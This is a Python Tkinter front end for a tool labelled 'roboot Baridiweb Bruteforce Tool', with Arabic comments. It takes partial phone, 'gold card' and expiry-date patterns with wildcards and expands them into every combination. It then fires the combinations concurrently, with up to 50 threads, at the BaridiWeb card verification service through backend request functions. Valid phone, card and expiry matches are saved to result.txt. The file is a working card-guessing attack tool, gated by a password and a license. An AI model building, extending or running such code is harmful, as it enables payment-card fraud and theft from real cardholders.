# -*- coding: utf-8 -*-
"""
واجهة رسومية لأداة التخمين
"""
import sys
import io
import threading
import queue
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from tkinter import *
from tkinter import ttk, scrolledtext, messagebox

# إصلاح مشكلة الترميز في Windows
if sys.platform == 'win32':
    sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')
    sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding='utf-8')

from backend.main import start, test_single_request
from backend.utils import generate_from_pattern, generate_expiry_date
from auth import show_password_dialog, show_license_info_dialog

class BruteforceGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("roboot- BaridiWeb")
        self.root.geometry("1000x750")
        self.root.resizable(True, True)
        
        # تنسيق الألوان الاحترافية
        self.bg_color = "#1e1e1e"
        self.fg_color = "#ffffff"
        self.accent_color = "#00d4ff"
        self.success_color = "#00ff88"
        self.error_color = "#ff4444"
        self.warning_color = "#ffaa00"
        
        self.root.configure(bg=self.bg_color)
        
        # متغيرات
        self.is_running = False
        self.stop_flag = False
        self.log_queue = queue.Queue()
        self.start_time = None
        self.total_attempts = 0
        self.total_combinations = 0
        self.attempts_lock = threading.Lock()  # Lock لحماية العداد
        self.success_found = False  # علامة للنجاح
        self.max_workers = 3  # عدد الـ Threads (يمكن تعديله)
        
        # إنشاء الواجهة
        self.create_widgets()
        
        # بدء فحص queue للـ logs
        self.check_log_queue()
    
    def create_widgets(self):
        """إنشاء عناصر الواجهة"""
        # Header Frame
        header_frame = Frame(self.root, bg=self.bg_color, height=80)
        header_frame.pack(fill=X, padx=0, pady=0)
        header_frame.pack_propagate(False)
        
        title_label = Label(header_frame, text="roboot Baridiweb Bruteforce Tool", 
                           font=("Segoe UI", 24, "bold"), 
                           bg=self.bg_color, fg=self.accent_color)
        title_label.pack(pady=15)
        
        subtitle_label = Label(header_frame, text="BaridiWeb Card Verification System", 
                             font=("Segoe UI", 10), 
                             bg=self.bg_color, fg="#888888")
        subtitle_label.pack()
        
        # Credit label
        credit_label = Label(header_frame, text="by : T9LISYA", 
                          font=("Segoe UI", 7), 
                          bg=self.bg_color, fg="#555555")
        credit_label.pack(side=RIGHT, padx=10, pady=5)
        
        # Main container
        main_container = Frame(self.root, bg=self.bg_color)
        main_container.pack(fill=BOTH, expand=True, padx=10, pady=5)
        
        # Left panel - Input
        left_panel = Frame(main_container, bg=self.bg_color)
        left_panel.pack(side=LEFT, fill=BOTH, padx=(0, 5), expand=False)
        
        # Input Frame
        input_frame = LabelFrame(left_panel, text="اداة تخمين سريعة", 
                                font=("Segoe UI", 11, "bold"),
                                bg=self.bg_color, fg=self.fg_color,
                                relief=FLAT, bd=1, highlightthickness=1,
                                highlightbackground="#333333", highlightcolor=self.accent_color)
        input_frame.pack(fill=X, pady=(0, 10))
        
        # Phone Number
        phone_frame = Frame(input_frame, bg=self.bg_color)
        phone_frame.pack(fill=X, padx=15, pady=10)
        Label(phone_frame, text="رقم الهاتف", font=("Segoe UI", 10),
              bg=self.bg_color, fg=self.fg_color).pack(anchor=W)
        self.phone_var = StringVar()
        phone_entry = Entry(phone_frame, textvariable=self.phone_var, 
                           font=("Segoe UI", 10), width=35,
                           bg="#2a2a2a", fg=self.fg_color, 
                           insertbackground=self.fg_color,
                           relief=FLAT, bd=5)
        phone_entry.pack(fill=X, pady=(5, 0))
        # تقييد إلى 10 أحرف فقط (أرقام و *)
        def clean_phone_value():
            current = self.phone_var.get()
            # إزالة المسافات والأحرف غير المسموحة
            cleaned = ''.join(c for c in current if c.isdigit() or c == '*')
            # تقييد إلى 10 أحرف
            if len(cleaned) > 10:
                cleaned = cleaned[:10]
            # تحديث القيمة إذا تغيرت
            if cleaned != current:
                self.phone_var.set(cleaned)
        
        # معالجة التغييرات (يعمل مع الإدخال واللصق)
        def on_phone_change(*args):
            self.root.after_idle(clean_phone_value)
        self.phone_var.trace('w', on_phone_change)
        
        # معالجة اللصق مباشرة
        def on_phone_paste(event):
            self.root.after(10, clean_phone_value)
            return None
        phone_entry.bind('<Control-v>', on_phone_paste)
        phone_entry.bind('<Shift-Insert>', on_phone_paste)  # Shift+Insert paste
        Label(phone_frame, text="(use * for guessing, max 10 digits, e.g., 0552*8554)", 
              font=("Segoe UI", 8), bg=self.bg_color, fg="#888888").pack(anchor=W, pady=(2, 0))
        
        # Card Number
        card_frame = Frame(input_frame, bg=self.bg_color)
        card_frame.pack(fill=X, padx=15, pady=10)
        Label(card_frame, text="رقم البطاقة الذهبية", font=("Segoe UI", 10),
              bg=self.bg_color, fg=self.fg_color).pack(anchor=W)
        self.card_var = StringVar()
        card_entry = Entry(card_frame, textvariable=self.card_var, 
                          font=("Segoe UI", 10), width=35,
                          bg="#2a2a2a", fg=self.fg_color,
                          insertbackground=self.fg_color,
                          relief=FLAT, bd=5)
        card_entry.pack(fill=X, pady=(5, 0))
        # تقييد إلى 16 حرف فقط (أرقام و *)
        def clean_card_value():
            current = self.card_var.get()
            # إزالة المسافات والأحرف غير المسموحة
            cleaned = ''.join(c for c in current if c.isdigit() or c == '*')
            # تقييد إلى 16 حرف
            if len(cleaned) > 16:
                cleaned = cleaned[:16]
            # تحديث القيمة إذا تغيرت
            if cleaned != current:
                self.card_var.set(cleaned)
        
        # معالجة التغييرات (يعمل مع الإدخال واللصق)
        def on_card_change(*args):
            self.root.after_idle(clean_card_value)
        self.card_var.trace('w', on_card_change)
        
        # معالجة اللصق مباشرة
        def on_card_paste(event):
            self.root.after(10, clean_card_value)
            return None
        card_entry.bind('<Control-v>', on_card_paste)
        card_entry.bind('<Shift-Insert>', on_card_paste)  # Shift+Insert paste
        Label(card_frame, text="(use * for guessing, max 16 digits, e.g., 1234****5678)", 
              font=("Segoe UI", 8), bg=self.bg_color, fg="#888888").pack(anchor=W, pady=(2, 0))
        
        # Expiry Pattern
        expiry_frame = Frame(input_frame, bg=self.bg_color)
        expiry_frame.pack(fill=X, padx=15, pady=10)
        Label(expiry_frame, text="تاريخ انتهاء الصلاحية", font=("Segoe UI", 10),
              bg=self.bg_color, fg=self.fg_color).pack(anchor=W)
        self.expiry_var = StringVar()
        expiry_entry = Entry(expiry_frame, textvariable=self.expiry_var, 
                            font=("Segoe UI", 10), width=35,
                            bg="#2a2a2a", fg=self.fg_color,
                            insertbackground=self.fg_color,
                            relief=FLAT, bd=5)
        expiry_entry.pack(fill=X, pady=(5, 0))
        
        # إضافة "/" تلقائياً بعد حرفين وتنظيف القيمة
        def on_expiry_change(*args):
            value = self.expiry_var.get()
            # إزالة "/" والمسافات
            cleaned = value.replace("/", "").replace(" ", "")
            # إزالة الأحرف غير المسموحة (أرقام و * فقط)
            cleaned = ''.join(c for c in cleaned if c.isdigit() or c == '*')
            # تقييد إلى 4 أحرف (MMYY)
            if len(cleaned) > 4:
                cleaned = cleaned[:4]
            # إضافة "/" بعد حرفين إذا كان هناك حرفين أو أكثر
            if len(cleaned) >= 2:
                cleaned = cleaned[:2] + "/" + cleaned[2:]
            # تحديث القيمة إذا تغيرت
            if cleaned != value:
                # منع loop لا نهائي
                self.expiry_var.trace_vdelete("w", self.expiry_trace_id)
                self.expiry_var.set(cleaned)
                self.expiry_trace_id = self.expiry_var.trace('w', on_expiry_change)
        
        # حفظ trace ID لإمكانية حذفه
        self.expiry_trace_id = self.expiry_var.trace('w', on_expiry_change)
        
        # معالجة اللصق مباشرة
        def on_expiry_paste(event):
            self.root.after(10, lambda: on_expiry_change())
            return None
        expiry_entry.bind('<Control-v>', on_expiry_paste)
        expiry_entry.bind('<Shift-Insert>', on_expiry_paste)  # Shift+Insert paste
        
        
        Label(expiry_frame, text="(e.g., **/26 or 10/*, auto-format: MM/YY)", 
              font=("Segoe UI", 8), bg=self.bg_color, fg="#888888").pack(anchor=W, pady=(2, 0))
        
        # Buttons Frame
        button_frame = Frame(left_panel, bg=self.bg_color)
        button_frame.pack(fill=X, pady=10)
        
        self.start_button = Button(button_frame, text="▶ Start", 
                                   command=self.start_bruteforce,
                                   font=("Segoe UI", 11, "bold"),
                                   bg=self.success_color, fg="#000000",
                                   relief=FLAT, bd=0, padx=20, pady=10,
                                   cursor="hand2", activebackground="#00cc66")
        self.start_button.pack(fill=X, pady=(0, 5))
        
        self.stop_button = Button(button_frame, text="⏹ Stop", 
                                  command=self.stop_bruteforce,
                                  font=("Segoe UI", 11, "bold"),
                                  bg=self.error_color, fg="#ffffff",
                                  relief=FLAT, bd=0, padx=20, pady=10,
                                  cursor="hand2", state=DISABLED,
                                  activebackground="#cc0000")
        self.stop_button.pack(fill=X, pady=(0, 5))
        
        Button(button_frame, text="Clear Logs", 
               command=self.clear_logs,
               font=("Segoe UI", 10),
               bg="#444444", fg=self.fg_color,
               relief=FLAT, bd=0, padx=20, pady=8,
               cursor="hand2", activebackground="#555555").pack(fill=X, pady=(0, 5))
        
        Button(button_frame, text="License Info", 
               command=show_license_info_dialog,
               font=("Segoe UI", 9),
               bg="#333333", fg=self.fg_color,
               relief=FLAT, bd=0, padx=20, pady=6,
               cursor="hand2", activebackground="#444444").pack(fill=X)
        
        # Threads setting
        threads_frame = Frame(button_frame, bg=self.bg_color)
        threads_frame.pack(fill=X, pady=(10, 0))
        Label(threads_frame, text="Threads:", font=("Segoe UI", 9),
              bg=self.bg_color, fg=self.fg_color).pack(side=LEFT, padx=(0, 5))
        self.threads_var = StringVar(value="3")
        threads_entry = Entry(threads_frame, textvariable=self.threads_var,
                             font=("Segoe UI", 9), width=10,
                             bg="#2a2a2a", fg=self.fg_color,
                             insertbackground=self.fg_color,
                             relief=FLAT, bd=5)
        threads_entry.pack(side=LEFT)
        Label(threads_frame, text="(1-50)", font=("Segoe UI", 8),
              bg=self.bg_color, fg="#888888").pack(side=LEFT, padx=(5, 0))
        
        # Statistics Frame
        stats_frame = LabelFrame(left_panel, text="Statistics", 
                                font=("Segoe UI", 11, "bold"),
                                bg=self.bg_color, fg=self.fg_color,
                                relief=FLAT, bd=1, highlightthickness=1,
                                highlightbackground="#333333")
        stats_frame.pack(fill=X, pady=(10, 0))
        
        stats_inner = Frame(stats_frame, bg=self.bg_color)
        stats_inner.pack(fill=X, padx=15, pady=15)
        
        self.total_label = Label(stats_inner, text="Total: 0", 
                                 font=("Segoe UI", 10, "bold"),
                                 bg=self.bg_color, fg=self.accent_color)
        self.total_label.pack(anchor=W, pady=5)
        
        self.attempts_label = Label(stats_inner, text="Attempts: 0", 
                                    font=("Segoe UI", 10),
                                    bg=self.bg_color, fg=self.fg_color)
        self.attempts_label.pack(anchor=W, pady=5)
        
        self.success_label = Label(stats_inner, text="Success: 0", 
                                  font=("Segoe UI", 10),
                                  bg=self.bg_color, fg=self.success_color)
        self.success_label.pack(anchor=W, pady=5)
        
        self.status_label = Label(stats_inner, text="Status: Ready", 
                                 font=("Segoe UI", 10),
                                 bg=self.bg_color, fg="#888888")
        self.status_label.pack(anchor=W, pady=5)
        
        # Progress bar
        self.progress_var = DoubleVar()
        self.progress_bar = ttk.Progressbar(stats_inner, variable=self.progress_var, 
                                           maximum=100, length=250,
                                           mode='determinate')
        self.progress_bar.pack(fill=X, pady=(10, 5))
        
        self.progress_text = Label(stats_inner, text="0%", 
                                  font=("Segoe UI", 9),
                                  bg=self.bg_color, fg="#888888")
        self.progress_text.pack()
        
        # Time info
        self.time_label = Label(stats_inner, text="Time: 00:00:00", 
                               font=("Segoe UI", 9),
                               bg=self.bg_color, fg="#888888")
        self.time_label.pack(anchor=W, pady=(10, 0))
        
        self.speed_label = Label(stats_inner, text="Speed: 0 req/s", 
                                font=("Segoe UI", 9),
                                bg=self.bg_color, fg="#888888")
        self.speed_label.pack(anchor=W, pady=2)
        
        # Right panel - Logs
        right_panel = Frame(main_container, bg=self.bg_color)
        right_panel.pack(side=RIGHT, fill=BOTH, expand=True, padx=(5, 0))
        
        log_frame = LabelFrame(right_panel, text="Live Logs", 
                              font=("Segoe UI", 11, "bold"),
                              bg=self.bg_color, fg=self.fg_color,
                              relief=FLAT, bd=1, highlightthickness=1,
                              highlightbackground="#333333")
        log_frame.pack(fill=BOTH, expand=True)
        
        self.log_text = scrolledtext.ScrolledText(log_frame, height=30, width=60, 
                                                  font=("Consolas", 9), wrap=WORD,
                                                  bg="#1a1a1a", fg=self.fg_color,
                                                  insertbackground=self.fg_color,
                                                  relief=FLAT, bd=5)
        self.log_text.pack(fill=BOTH, expand=True, padx=5, pady=5)
        
        # تنسيق الـ logs
        self.log_text.tag_config("info", foreground="#cccccc")
        self.log_text.tag_config("success", foreground=self.success_color, 
                                font=("Consolas", 9, "bold"))
        self.log_text.tag_config("error", foreground=self.error_color)
        self.log_text.tag_config("trying", foreground=self.warning_color)
        self.log_text.tag_config("header", foreground=self.accent_color, 
                                font=("Consolas", 10, "bold"))
        self.log_text.tag_config("stats", foreground="#888888")
    
    def log(self, message, tag="info"):
        """إضافة رسالة إلى الـ log"""
        self.log_queue.put((message, tag))
    
    def check_log_queue(self):
        """فحص queue وإضافة الرسائل إلى الـ log"""
        try:
            while True:
                message, tag = self.log_queue.get_nowait()
                self.log_text.insert(END, message + "\n", tag)
                self.log_text.see(END)
        except queue.Empty:
            pass
        finally:
            self.root.after(50, self.check_log_queue)
    
    def update_time(self):
        """تحديث الوقت والسرعة"""
        if self.is_running and self.start_time:
            elapsed = time.time() - self.start_time
            hours = int(elapsed // 3600)
            minutes = int((elapsed % 3600) // 60)
            seconds = int(elapsed % 60)
            self.time_label.config(text=f"Time: {hours:02d}:{minutes:02d}:{seconds:02d}")
            
            if elapsed > 0:
                speed = self.total_attempts / elapsed
                self.speed_label.config(text=f"Speed: {speed:.2f} req/s")
        
        if self.is_running:
            self.root.after(1000, self.update_time)
    
    def clear_logs(self):
        """مسح الـ logs"""
        self.log_text.delete(1.0, END)
    
    def update_stats(self, total=0, attempts=0, success=0, status="Ready"):
        """تحديث الإحصائيات"""
        self.total_label.config(text=f"Total: {total:,}")
        self.attempts_label.config(text=f"Attempts: {attempts:,}")
        self.success_label.config(text=f"Success: {success}")
        self.status_label.config(text=f"Status: {status}")
        if total > 0:
            progress = (attempts / total) * 100
            self.progress_var.set(progress)
            self.progress_text.config(text=f"{progress:.1f}%")
    
    def start_bruteforce(self):
        """بدء عملية التخمين"""
        if self.is_running:
            return
        
        phone = self.phone_var.get().strip()
        card = self.card_var.get().strip()
        expiry = self.expiry_var.get().strip()
        
        if not phone or not card or not expiry:
            messagebox.showerror("Error", "Please fill all fields!")
            return
        
        # حساب التوليفات
        try:
            self.log("=" * 70, "header")
            self.log("Calculating combinations...", "header")
            self.log("=" * 70, "header")
            
            phone_values = list(generate_from_pattern(phone))
            card_values = list(generate_from_pattern(card))
            expiry_values = list(generate_expiry_date(expiry))
            
            total = len(phone_values) * len(card_values) * len(expiry_values)
            self.total_combinations = total
            
            self.log(f"Phone numbers: {len(phone_values):,}", "stats")
            self.log(f"Card numbers: {len(card_values):,}", "stats")
            self.log(f"Expiry dates: {len(expiry_values):,}", "stats")
            self.log(f"Total combinations: {total:,}", "header")
            self.log("=" * 70, "header")
            self.log("", "info")
            
            if total > 1000000:
                if not messagebox.askyesno("Warning", 
                    f"This will try {total:,} combinations. Continue?"):
                    return
            
            # الحصول على عدد الـ Threads
            try:
                threads_count = int(self.threads_var.get())
                if threads_count < 1:
                    threads_count = 1
                elif threads_count > 50:
                    threads_count = 50
                self.max_workers = threads_count
            except:
                self.max_workers = 3
            
            self.is_running = True
            self.stop_flag = False
            self.total_attempts = 0
            self.success_found = False
            self.start_time = time.time()
            self.start_button.config(state=DISABLED)
            self.stop_button.config(state=NORMAL)
            self.update_stats(total=total, attempts=0, success=0, status=f"Running... ({self.max_workers} threads)")
            self.update_time()
            
            # بدء التخمين في thread منفصل
            thread = threading.Thread(target=self.run_bruteforce, 
                                     args=(phone, card, expiry, phone_values, 
                                           card_values, expiry_values, total),
                                     daemon=True)
            thread.start()
            
        except Exception as e:
            self.log(f"Error: {e}", "error")
            messagebox.showerror("Error", str(e))
            self.is_running = False
            self.start_button.config(state=NORMAL)
            self.stop_button.config(state=DISABLED)
    
    def try_combination(self, phone, card, expiry, total):
        """محاولة توليفة واحدة (تُستخدم في Threading)"""
        # التحقق من التوقف قبل البدء
        if self.stop_flag or self.success_found:
            return None
        
        from backend.request_sender import send_request
        from backend.parser import is_success
        from backend.utils import format_phone, format_card
        
        phone_display = format_phone(phone)
        card_display = format_card(card)
        
        try:
            # التحقق مرة أخرى قبل الإرسال
            if self.stop_flag or self.success_found:
                return None
            
            # تحديث العداد
            with self.attempts_lock:
                if self.success_found:
                    return None
                self.total_attempts += 1
                current_attempt = self.total_attempts
            
            # عرض المحاولة
            self.log(f"[{current_attempt}/{total}] Trying: {phone_display} | {card_display} | {expiry}", "trying")
            
            # تحديث الإحصائيات
            self.root.after(0, lambda a=current_attempt: self.update_stats(
                total=total, attempts=a, 
                success=0, status=f"Running... ({self.max_workers} threads)"))
            
            # إرسال الطلب
            response_text, error, response_url = send_request(phone, card, expiry)
            
            # التحقق مرة أخرى بعد الإرسال
            if self.success_found:
                return None
            
            if error:
                self.log(f"Error: {error}", "error")
                return None
            
            # التحقق من النجاح
            success_result = is_success(response_text, debug=False)
            
            if success_result:
                # التحقق مرة أخرى قبل حفظ النتيجة
                with self.attempts_lock:
                    if self.success_found:
                        return None
                    self.success_found = True
                
                # تم العثور على بيانات صحيحة!
                self.log("", "info")
                self.log("=" * 70, "success")
                self.log(">>> FOUND VALID DATA! <<<", "success")
                self.log("=" * 70, "success")
                self.log(f"Phone: {phone} ({phone_display})", "success")
                self.log(f"Card: {card} ({card_display})", "success")
                self.log(f"Expiry: {expiry}", "success")
                self.log("=" * 70, "success")
                
                # حفظ النتيجة
                result = f"Phone: {phone} ({phone_display})\nCard: {card} ({card_display})\nExpiry: {expiry}\n"
                try:
                    with open("result.txt", "w", encoding="utf-8") as f:
                        f.write(result)
                    self.log("Result saved to result.txt", "success")
                except Exception as e:
                    self.log(f"Error saving result: {e}", "error")
                
                # تحديث الإحصائيات
                self.root.after(0, lambda a=current_attempt, p=phone, c=card, e=expiry: self.update_stats(
                    total=total, attempts=a, 
                    success=1, status="SUCCESS!"))
                
                # عرض رسالة النجاح
                self.root.after(0, lambda p=phone, c=card, e=expiry: messagebox.showinfo("Success", 
                    f"Valid data found!\n\nPhone: {p}\nCard: {c}\nExpiry: {e}\n\nSaved to result.txt"))
                
                return {"phone": phone, "card": card, "expiry": expiry, "success": True}
            
            return None
            
        except Exception as e:
            if not self.success_found:
                self.log(f"Request error: {e}", "error")
            return None
    
    def run_bruteforce(self, phone_pattern, card_pattern, expiry_pattern, 
                       phone_values, card_values, expiry_values, total):
        """تشغيل التخمين باستخدام Threading متعدد"""
        success_count = 0
        try:
            # إنشاء قائمة بجميع التوليفات
            combinations = []
            for phone in phone_values:
                for card in card_values:
                    for expiry in expiry_values:
                        combinations.append((phone, card, expiry))
            
            self.log(f"Starting brute force with {self.max_workers} threads...", "header")
            self.log(f"Total combinations: {len(combinations):,}", "stats")
            
            # استخدام ThreadPoolExecutor لإرسال الطلبات بشكل متوازي
            with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
                # إرسال جميع المهام
                futures = []
                for phone, card, expiry in combinations:
                    if self.stop_flag or self.success_found:
                        break
                    future = executor.submit(self.try_combination, phone, card, expiry, total)
                    futures.append(future)
                
                # انتظار النتائج
                for future in as_completed(futures):
                    # التحقق من التوقف أو النجاح
                    if self.stop_flag or self.success_found:
                        # إيقاف المهام المتبقية
                        for f in futures:
                            if not f.done():
                                f.cancel()
                        break
                    
                    try:
                        result = future.result(timeout=0.1)
                        if result and result.get("success"):
                            success_count = 1
                            # إيقاف جميع المهام المتبقية
                            for f in futures:
                                if not f.done():
                                    f.cancel()
                            break
                    except Exception as e:
                        # تجاهل الأخطاء في المهام الملغاة
                        if "cancelled" not in str(e).lower():
                            continue
                    
                    # التحقق مرة أخرى بعد كل نتيجة
                    if self.success_found:
                        for f in futures:
                            if not f.done():
                                f.cancel()
                        break
            
            if not self.success_found and not self.stop_flag:
                self.log("", "info")
                self.log("=" * 70, "error")
                self.log("No valid data found", "error")
                self.log("=" * 70, "error")
                self.root.after(0, lambda: self.update_stats(
                    total=total, attempts=self.total_attempts, 
                    success=success_count, status="Finished"))
                self.root.after(0, lambda: messagebox.showinfo("Finished", 
                    "Brute force completed. No valid data found."))
            
        except Exception as e:
            self.log(f"Error: {e}", "error")
            import traceback
            self.log(traceback.format_exc(), "error")
            self.root.after(0, lambda: messagebox.showerror("Error", str(e)))
        finally:
            self.is_running = False
            self.root.after(0, lambda: self.start_button.config(state=NORMAL))
            self.root.after(0, lambda: self.stop_button.config(state=DISABLED))
            if not self.stop_flag:
                self.root.after(0, lambda: self.update_stats(
                    total=total, attempts=self.total_attempts, 
                    success=success_count, status="Finished"))
    
    def stop_bruteforce(self):
        """إيقاف عملية التخمين"""
        if self.is_running:
            self.stop_flag = True
            self.log("Stopping...", "error")
            self.update_stats(status="Stopping...")

def main():
    # التحقق من كلمة المرور أولاً
    if not show_password_dialog():
        print("Access denied. Incorrect password.")
        return
    
    root = Tk()
    app = BruteforceGUI(root)
    root.mainloop()

if __name__ == "__main__":
    main()
